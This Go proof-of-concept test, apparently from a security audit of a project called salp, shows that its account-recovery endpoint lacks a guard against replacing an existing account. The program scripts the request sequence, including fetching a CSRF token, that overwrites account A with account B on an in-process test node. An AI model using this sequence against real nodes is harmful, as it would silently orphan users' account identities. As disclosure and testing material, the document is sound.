// PoC5: Account recovery silently REPLACES an existing account.
// handleAccountCreate returns 409 when an account exists, but
// handleAccountRecover has no such guard: a second /api/account/recover with a
// different recovery code overwrites account.sealed and re-issues the device
// cert under the NEW account root. The old account identity is orphaned on
// disk with no confirmation path. (node/account.go: handleAccountRecover
// lacks the `d.account.account != nil` check that handleAccountCreate has.)
package main

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"

	"github.com/w3743/salp/pkg/identity"
	"github.com/w3743/salp/pkg/node"
)

func main() {
	fail := 0
	report := func(name string, ok bool, detail string) {
		status := "OK  "
		if !ok {
			status = "FAIL"
			fail++
		}
		fmt.Printf("[%s] %s: %s\n", status, name, detail)
	}

	dir, _ := os.MkdirTemp("", "salp-poc5-")
	defer os.RemoveAll(dir)

	n, err := node.New(node.Config{Mode: "desktop", Role: "leaf", DataDir: dir})
	if err != nil {
		panic(err)
	}
	defer n.Close(context.Background())

	call := func(method, path, body string) (int, map[string]any) {
		var r *http.Request
		if body != "" {
			r = httptest.NewRequest(method, "http://127.0.0.1"+path, strings.NewReader(body))
		} else {
			r = httptest.NewRequest(method, "http://127.0.0.1"+path, nil)
		}
		r.RemoteAddr = "127.0.0.1:10101"
		r.Header.Set("X-Salp-CSRF", csrfOf(n))
		w := httptest.NewRecorder()
		n.Handler().ServeHTTP(w, r)
		var out map[string]any
		if w.Code == http.StatusOK {
			_ = json.Unmarshal(w.Body.Bytes(), &out)
		}
		return w.Code, out
	}

	// Create account A.
	_, createRes := call(http.MethodPost, "/api/account/create", `{"display_name":"Alice","device_name":"Laptop"}`)
	accountA, _ := createRes["account_id"].(string)
	recA, _ := createRes["recovery_code"].(string)
	report("account A created", accountA != "" && strings.HasPrefix(recA, "SALP-ACC1-"), fmt.Sprintf("account_id=%s", accountA))

	// Create a second, unrelated account B elsewhere and take its recovery code.
	accB, _ := identity.GenerateAccount("Bob")
	recB, _ := accB.RecoveryCode()

	// Recover with B's code on the device that already holds A.
	code, out := call(http.MethodPost, "/api/account/recover", fmt.Sprintf(`{"recovery_code":"%s","display_name":"Bob"}`, recB))
	accountB := ""
	if out != nil {
		accountB, _ = out["account_id"].(string)
	}
	report("recover with account B's code succeeds (no 409 guard)", code == http.StatusOK, fmt.Sprintf("code=%d account_id=%s", code, accountB))
	report("account silently replaced A -> B", accountB == accB.AccountID && accountB != accountA, fmt.Sprintf("A=%s B=%s now=%s", accountA[:8], accB.AccountID[:8], accountB[:8]))

	// Persisted state now points at B; A's seed is gone from disk.
	_, stRes := call(http.MethodGet, "/api/account", "")
	nowID, _ := stRes["account_id"].(string)
	report("status reports the new account", nowID == accountB, fmt.Sprintf("status account_id=%s", nowID))

	if fail > 0 {
		os.Exit(1)
	}
}

func csrfOf(n *node.Node) string {
	r := httptest.NewRequest(http.MethodGet, "http://127.0.0.1/api/settings", nil)
	r.RemoteAddr = "127.0.0.1:10101"
	r.Header.Set("X-Salp-Terminal", "1")
	w := httptest.NewRecorder()
	n.Handler().ServeHTTP(w, r)
	var out struct {
		Csrf string `json:"csrf"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &out)
	return out.Csrf
}
